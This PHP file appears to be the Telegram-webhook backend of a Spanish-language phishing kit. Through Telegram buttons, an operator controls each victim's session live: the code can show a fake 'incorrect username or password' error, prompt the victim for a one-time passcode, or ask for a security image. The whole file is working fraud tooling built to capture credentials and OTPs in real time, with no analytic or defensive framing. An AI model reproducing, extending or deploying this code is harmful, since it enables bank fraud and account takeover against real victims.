<?php
require_once __DIR__ . '/config.php';

if (TELEGRAM_WEBHOOK_SECRET !== '') {
    $secretHeader = $_SERVER['HTTP_X_TELEGRAM_BOT_API_SECRET_TOKEN'] ?? '';
    if (!hash_equals(TELEGRAM_WEBHOOK_SECRET, $secretHeader)) {
        http_response_code(403);
        echo 'Forbidden';
        exit;
    }
}

$update = json_decode(file_get_contents('php://input') ?: '', true);
if (!is_array($update) || empty($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = (string) ($cb['id'] ?? '');
$fromId = (string) ($cb['from']['id'] ?? '');
$chatId = (string) ($cb['message']['chat']['id'] ?? '');

if ($chatId !== (string) TELEGRAM_CHAT_ID || ($fromId !== '' && $fromId !== (string) TELEGRAM_CHAT_ID)) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$data = (string) ($cb['data'] ?? '');
$messageId = isset($cb['message']['message_id']) ? (int) $cb['message']['message_id'] : null;

$parts = explode(':', $data, 3);
if (count($parts) !== 3 || $parts[0] !== 'action') {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '⚠️ Acción no reconocida',
    ]);
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$actionsMap = [
    'error_login' => [
        'command' => 'error_login',
        'status' => 'user',
        'error' => 'El usuario o la contraseña no son correctos. Inténtalo de nuevo.',
        'toast' => '❌ Error login enviado',
        'label' => '❌ Error login enviado',
    ],
    'pedir_otp' => [
        'command' => 'pedir_otp',
        'status' => 'congrats_identity',
        'error' => '',
        'toast' => '📲 Pedir OTP activado',
        'label' => '📲 Pedir OTP enviado',
    ],
    'pedir_imagen' => [
        'command' => 'pedir_imagen',
        'status' => 'security_image',
        'error' => '',
        'toast' => '🖼️ Pedir imagen activado',
        'label' => '🖼️ Pedir imagen de seguridad (1–12)',
    ],
];

if (!isset($actionsMap[$action])) {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '⚠️ Acción inválida',
    ]);
    exit;
}

$cfg = $actionsMap[$action];
$found = false;
$msgToSync = '';

with_sessions_lock(function (array &$sessions) use ($sessionId, $messageId, $cfg, &$found, &$msgToSync) {
    if (!isset($sessions[$sessionId])) {
        return;
    }
    $found = true;
    $s =& $sessions[$sessionId];
    if ($messageId !== null && $messageId > 0 && empty($s['telegram_message_id'])) {
        $s['telegram_message_id'] = $messageId;
    }
    $s['command'] = $cfg['command'];
    $s['status'] = $cfg['status'];
    $s['error_message'] = $cfg['error'];
    $s['command_seq'] = ((int) ($s['command_seq'] ?? 0)) + 1;
    $s['updated_at'] = date('Y-m-d H:i:s');
    $s['last_extra_line'] = '📡 Última acción: <b>' . $cfg['label'] . '</b>';
    $msgToSync = build_session_telegram_text($s, $s['last_extra_line']);
});

if (!$found) {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '❌ Sesión no encontrada',
        'show_alert' => true,
    ]);
    exit;
}

with_sessions_lock(function (array &$sessions) use ($sessionId, $msgToSync) {
    if (isset($sessions[$sessionId])) {
        sync_single_session_message($sessionId, $sessions[$sessionId], $msgToSync);
    }
});

telegram_request('answerCallbackQuery', [
    'callback_query_id' => $callbackId,
    'text' => $cfg['toast'],
]);

echo 'OK';
